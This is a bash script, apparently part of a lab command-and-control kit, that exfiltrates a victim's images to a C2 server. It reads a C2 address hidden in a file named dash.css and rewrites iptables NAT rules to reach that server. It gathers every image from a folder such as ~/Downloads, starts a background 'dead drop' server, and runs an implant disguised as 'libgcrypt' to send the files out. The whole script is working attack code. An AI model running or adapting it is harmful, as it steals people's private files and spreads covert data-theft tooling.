#!/usr/bin/env bash
# Grab every image in a folder (default ~/Downloads) and exfiltrate it to the C2.
#
#   ./exfil-downloads.sh                 # ~/Downloads
#   ./exfil-downloads.sh /root/Pictures  # any folder
#   HOST=192.168.1.6 ./exfil-downloads.sh   # force the C2 host ip (bridged lab)
#
# It sets up reachability to the C2, gathers the images into a staging dir, then
# runs the implant's --exfil on that dir. The images land in the C2's
# received/exfil-<ts>.tgz (pull them with ./pull-exfil.sh or the C2's :8080 page).
set -euo pipefail
cd "$(dirname "$0")"

SRC="${1:-$HOME/Downloads}"
STAGE="${STAGE:-/tmp/podamn-images}"
SUPPORT="${SUPPORT_URL:-http://127.0.0.1:8081/ejejejdfbbebe/nodejs.org/refs/heads/main/static/dash.css}"
PORT="${PORT:-8080}"

say() { echo "[*] $*"; }
die() { echo "[!] $*" >&2; exit 1; }

[ "$(id -u)" = 0 ] && SUDO="" || SUDO="sudo"

resolve_c2() { python3 -c "import resolver;print(resolver.resolve(open('dash.css').read()))"; }
C2="$(resolve_c2)"
say "resolved C2  $C2"

# --- 1. make the C2 reachable from here --------------------------------------
# a stale loopback alias would send the beacon back to us - drop it
if ip -o addr show dev lo | grep -q "$C2/32"; then
  $SUDO ip addr del "$C2/32" dev lo && say "removed stale lo alias $C2"
fi

# VirtualBox NAT? then the host is 10.0.2.2 -> DNAT the resolved C2 there
if [ -z "${HOST:-}" ] && ip -4 addr show dev eth0 2>/dev/null | grep -q 'inet 10\.0\.2\.'; then
  HOST="10.0.2.2"
fi
if [ -n "${HOST:-}" ]; then
  say "pointing C2 $C2 at host $HOST (DNAT)"
  $SUDO iptables -t nat -D OUTPUT -d "$C2" -j DNAT --to-destination "$HOST" 2>/dev/null || true
  $SUDO iptables -t nat -A OUTPUT -d "$C2" -j DNAT --to-destination "$HOST"
fi

if curl -s -m 5 "http://$C2:$PORT/" >/dev/null; then
  say "C2 is reachable on http://$C2:$PORT/"
else
  die "C2 not reachable on $C2:$PORT - is c2_host.py running? (use HOST=<ip> to override)"
fi

# --- 2. gather the images -----------------------------------------------------
[ -d "$SRC" ] || die "no such folder: $SRC"
rm -rf "$STAGE"; mkdir -p "$STAGE"
n=0
while IFS= read -r -d '' f; do
  if cp -- "$f" "$STAGE/" 2>/dev/null; then n=$((n+1)); fi
done < <(find "$SRC" -type f \( \
  -iname '*.png' -o -iname '*.jpg' -o -iname '*.jpeg' -o -iname '*.gif' \
  -o -iname '*.bmp' -o -iname '*.webp' -o -iname '*.tif' -o -iname '*.tiff' \
  -o -iname '*.svg' -o -iname '*.heic' -o -iname '*.avif' \) -print0)
say "found $n image(s) under $SRC"
[ "$n" -gt 0 ] || die "no images found under $SRC"
ls -lh "$STAGE"

# --- 3. start the dead drop and exfil ----------------------------------------
pkill -f dropbox_server.py 2>/dev/null || true
RUN_TMP="$(mktemp -d)"
setsid nohup python3 dropbox_server.py >"$RUN_TMP/dropbox.log" 2>&1 < /dev/null &
sleep 1

say "exfiltrating $STAGE -> C2"
SUPPORT_URL="$SUPPORT" ./libgcrypt --exfil "$STAGE"
say "done - retrieve it from the C2 (received/exfil-*.tgz)"
